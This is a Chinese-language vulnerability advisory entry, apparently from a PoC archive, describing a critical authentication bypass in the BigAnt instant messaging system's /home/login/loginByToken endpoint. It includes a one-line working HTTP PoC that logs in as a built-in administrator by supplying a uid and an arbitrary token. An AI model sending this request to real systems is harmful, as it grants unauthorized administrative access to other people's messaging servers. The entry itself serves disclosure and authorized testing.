---
title: 杭州九麒科技-BigAnt即时通讯系统 /home/login/loginByToken 权限绕过漏洞
cve: ''
severity: 严重
type: 权限绕过
vendor: ''
product: BigAnt即时通讯系统
published: '2026-02-25'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/D7yupOpFP2pcT6EYZ_JIDFjWz2XiLMRg4kWkhIC_uKij8mj5jK3_MMBV3FAcQV64dbFyjtENkTHwCnTg1bYvQSZa7ixjNpfUUnM9t4fRE3TrROOdspD_aBoiwwgX3kNxRjk2ClUAuQfYYTl2dlcAPw
references:
- https://mrxn.net/jswz/bigant-loginByToken-authbypass.html
- https://www.gm7.org/archives/41942
- https://security.zone.ci/secarticles/wx/498065.html
- https://cn-sec.com/archives/5001000.html
- https://www.ddpoc.com/DVB-2026-10820.html
- https://www.gm7.org/archives/41769
- https://zone.ci/secarticles/wx/496458.html
- https://cn-sec.com/archives/tag/loginbytoken
- https://mrxn.net/record/202602
---

# 杭州九麒科技-BigAnt即时通讯系统 /home/login/loginByToken 权限绕过漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D7yupOpFP2pcT6EYZ_JIDFjWz2XiLMRg4kWkhIC_uKij8mj5jK3_MMBV3FAcQV64dbFyjtENkTHwCnTg1bYvQSZa7ixjNpfUUnM9t4fRE3TrROOdspD_aBoiwwgX3kNxRjk2ClUAuQfYYTl2dlcAPw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：权限绕过
- **影响产品**：BigAnt即时通讯系统
- **收录日期**：2026-02-25
- **PoC 状态**：Public

## 描述

杭州九麒科技 BigAnt 即时通讯系统在 /home/login/loginByToken 接口存在权限绕过漏洞。该接口在处理 uid 与 token 参数时未对 token 的有效性进行严格校验，攻击者可通过构造特定请求直接以系统内置高权限账号（如系统管理员、安全管理员、审计管理员、超级管理员等）身份登录系统，无需提供真实有效的认证凭据，从而实现未授权访问。

## PoC

```http
GET /home/login/loginByToken?uid=4&token=asdasdasdadasadad HTTP/1.1
```

独立文件：[`pocs/2026/2026_杭州九麒科技-bigant即时通讯系统-home-login-loginbytoken-权限绕过漏洞.http`](../../pocs/2026/2026_杭州九麒科技-bigant即时通讯系统-home-login-loginbytoken-权限绕过漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/bigant-loginByToken-authbypass.html
- https://www.gm7.org/archives/41942
- https://security.zone.ci/secarticles/wx/498065.html
- https://cn-sec.com/archives/5001000.html
- https://www.ddpoc.com/DVB-2026-10820.html
- https://www.gm7.org/archives/41769
- https://zone.ci/secarticles/wx/496458.html
- https://cn-sec.com/archives/tag/loginbytoken
- https://mrxn.net/record/202602
